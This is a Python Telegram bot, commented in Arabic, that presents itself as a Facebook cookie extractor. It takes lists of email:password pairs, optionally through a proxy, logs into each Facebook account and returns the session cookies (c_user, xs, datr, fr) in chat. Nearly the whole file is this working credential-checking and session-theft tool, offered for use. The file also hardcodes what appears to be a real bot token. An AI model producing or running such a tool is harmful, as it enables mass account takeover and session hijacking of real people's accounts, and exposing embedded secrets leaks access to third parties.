import asyncio
import re
import json
import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, WebAppInfo
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# ================== إعداداتك ==================
# هات التوكن من BotFather
BOT_TOKEN = "8912580644:AAEUSZwQrj09_0tuImiX80r4z4u0vV1ks1U"
# رابط Netlify بتاعك
WEBAPP_URL = "https://friendly-platypus-bde4fb.netlify.app"
# =============================================

# ================== دالة تسجيل الدخول لفيسبوك ==================
async def facebook_login(email, password, proxy=None):
    try:
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
            'Accept-Language': 'ar,en-US;q=0.7,en;q=0.3',
        }
        
        async with aiohttp.ClientSession(headers=headers) as session:
            async with session.get('https://ar-ar.facebook.com/login/') as resp:
                html = await resp.text()
            
            lsd_match = re.search(r'name="lsd" value="([^"]+)"', html)
            if not lsd_match:
                return None
            
            login_data = {
                'email': email,
                'pass': password,
                'lsd': lsd_match.group(1),
                'login': 'تسجيل الدخول'
            }
            
            async with session.post('https://ar-ar.facebook.com/login/device-based/validate/',
                                   data=login_data,
                                   allow_redirects=True) as resp:
                
                cookies_list = []
                for cookie in session.cookie_jar:
                    if cookie.key in ['c_user', 'xs', 'datr', 'fr']:
                        cookies_list.append(f"{cookie.key}={cookie.value}")
                
                if 'c_user' in str(cookies_list):
                    return "; ".join(cookies_list)
                return None
    except Exception as e:
        print(f"خطأ: {e}")
        return None

# ================== أزرار البوت ==================
def get_main_keyboard():
    keyboard = [
        [InlineKeyboardButton("🚀 فتح التطبيق", web_app=WebAppInfo(url=WEBAPP_URL))]
    ]
    return InlineKeyboardMarkup(keyboard)

# ================== استقبال البيانات من الواجهة ==================
async def webapp_data_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    data = update.message.web_app_data.data
    
    try:
        payload = json.loads(data)
        accounts = payload.get('accounts', [])
        proxy = payload.get('proxy', None)
        
        if not accounts:
            await update.message.reply_text("❌ لم يتم العثور على حسانات")
            return
        
        await update.message.reply_text(f"✅ تم استلام {len(accounts)} حساب\n🔄 جاري المعالجة...")
        
        results = []
        for i, (email, password) in enumerate(accounts, 1):
            await update.message.reply_text(f"🔄 جاري معالجة {i}/{len(accounts)}: {email}")
            
            cookies = await facebook_login(email, password, proxy=proxy if proxy else None)
            
            if cookies:
                results.append(f"✅ {email}\n{cookies}\n{'-'*40}")
            else:
                results.append(f"❌ {email}\nفشل تسجيل الدخول\n{'-'*40}")
            
            await asyncio.sleep(1)
        
        final_result = "🍪 **نتائج استخراج الكوكيز:**\n\n" + "\n\n".join(results)
        
        if len(final_result) > 4000:
            for i in range(0, len(final_result), 4000):
                await update.message.reply_text(final_result[i:i+4000], parse_mode="Markdown")
        else:
            await update.message.reply_text(final_result, parse_mode="Markdown")
            
    except Exception as e:
        await update.message.reply_text(f"❌ خطأ: {str(e)}")

# ================== أمر /start ==================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "🤖 **بوت استخراج كوكيز فيسبوك**\n\n"
        "اضغط على الزر أدناه لفتح التطبيق:\n\n"
        "• اكتب الحسانات (كل سطر: email:password)\n"
        "• أضف بروكسي اختياري\n"
        "• شاهد الإعلان\n"
        "• اضغط استخراج الكوكيز\n\n"
        "✨ النتيجة هتظهر هنا مباشرة",
        reply_markup=get_main_keyboard()
    )

# ================== تشغيل البوت ==================
def main():
    app = Application.builder().token(BOT_TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(MessageHandler(filters.StatusUpdate.WEB_APP_DATA, webapp_data_handler))
    
    print("=" * 50)
    print("✅ بوت استخراج كوكيز فيسبوك شغال...")
    print(f"🔗 رابط التطبيق: {WEBAPP_URL}")
    print("=" * 50)
    
    app.run_polling()

if __name__ == "__main__":
    main()